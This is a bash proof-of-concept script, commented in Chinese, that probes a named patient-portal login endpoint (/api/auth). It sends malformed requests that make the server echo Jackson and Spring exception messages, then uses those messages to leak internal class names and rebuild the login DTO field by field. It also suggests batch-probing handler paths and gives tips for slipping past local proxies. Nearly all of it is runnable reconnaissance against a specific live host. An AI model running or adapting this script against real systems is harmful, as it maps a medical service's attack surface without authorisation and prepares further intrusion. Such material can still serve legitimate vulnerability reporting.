#!/usr/bin/env bash
# Medisafe 患者门户 POST /api/auth —— Jackson 反序列化异常原文回显，泄露内部 DTO 全限定类名与必填字段
# 只读探测：仅发送畸形/空 JSON，不提交任何凭据，不做登录尝试
set -u

WEB_HOST="${WEB_HOST:-https://web.medisafe.com}"

echo '== 1) 基线：空 JSON 体，触发 Jackson InstantiationException =='
curl -sk --noproxy '*' -D - \
  -H 'Content-Type: application/json' \
  -H 'Accept: application/json' \
  --data '{}' "$WEB_HOST/api/auth"
# 预期 HTTP/1.1 500，Content-Length: 343
# {"error":"INTERNAL_SERVER_ERROR","status":500,
#  "message":"JSON parse error: Instantiation of [simple type, class com.medisafe.patientportal.dto.CredentialsDto] value failed for JSON property username due to missing (therefore NULL) value for creator parameter username which is a non-nullable type",
#  "timestamp":"2026-11-06T22:22:38.899994677Z"}
#
# 判据：message 中出现 [simple type, class <包名>.<类名>] + "creator parameter <name> ... non-nullable type"
#      → 内部全限定类名 + 必填字段名 + 不可空约束 三者同时泄露

echo
echo '== 2) 换成别的字段名（缺 username），确认报错不是拼写问题而是 DTO 真约束 =='
curl -sk --noproxy '*' -D - \
  -H 'Content-Type: application/json' \
  --data '{"account":"x@example.com","password":"y"}' "$WEB_HOST/api/auth"
# 预期同样 500 / len=343，同一 DTO 类名与 missing username 文案

echo
echo '== 3) DTO 契约逐字段还原（oracle：每次补一个候选字段，看报错字段是否前移/消失） =='
for BODY in '{"username":"x"}' \
            '{"username":"x","password":"y"}' ; do
  echo "-- body: $BODY"
  curl -sk --noproxy '*' -o - -w '\n[http_code=%{http_code} size=%{size_download}]\n' \
    -H 'Content-Type: application/json' \
    --data "$BODY" "$WEB_HOST/api/auth"
  # 报错里出现新的 "missing creator parameter <next>"  → 前一个字段已被接受
  # 报错转为 400 / 业务错误（如账号或密码错误）       → 契约已凑齐
  # 出现 "Unrecognized field ... not marked as ignorable (N known properties: ...)" → 直接拿全字段清单
done

echo
echo '== 4) 旁证：错误 Content-Type 原文回显，证明 message 字段未清洗 =='
curl -sk --noproxy '*' -D - \
  -H 'Content-Type: application/x-www-form-urlencoded' \
  --data 'username=a&password=b' "$WEB_HOST/api/auth"
# 预期 HTTP/1.1 500
# {"error":"INTERNAL_SERVER_ERROR","status":500,
#  "message":"Content-Type 'application/x-www-form-urlencoded;charset=UTF-8' is not supported",
#  "timestamp":"..."}

echo
echo '== 5) 旁证：Spring NoResourceFoundException 原文回显（静态资源 handler 名 + 请求路径） =='
curl -sk --noproxy '*' -D - "$WEB_HOST/api/env.js"
# 预期 HTTP/1.1 500
# {"error":"INTERNAL_SERVER_ERROR","status":500,
#  "message":"No static resource api/env.js for request '/api/env.js'.",
#  "timestamp":"..."}
#
# 与 /api/auth 同源：同一 Spring 异常处理器把 Exception#getMessage() 直接放进响应体。
# 可借此批量探测目标 handler 命名习惯与路径映射。

echo
echo '== 负控 / 失败排查提示 =='
echo '* 若只拿到 {"error":"INTERNAL_SERVER_ERROR","status":500} 无 message → 被前置网关或自定义处理器截断，换端点或看原始头。'
echo '* 若返回 401 "No credentials sent" → 打到了 /api/user/* 需要 Authorization 头的面，不是本漏洞。'
echo '* 本机有 TUN / fake-IP DNS / 全局代理 → curl 必加 --noproxy "*"；必要时先 DoH 取真实 A 再 --resolve 钉住。'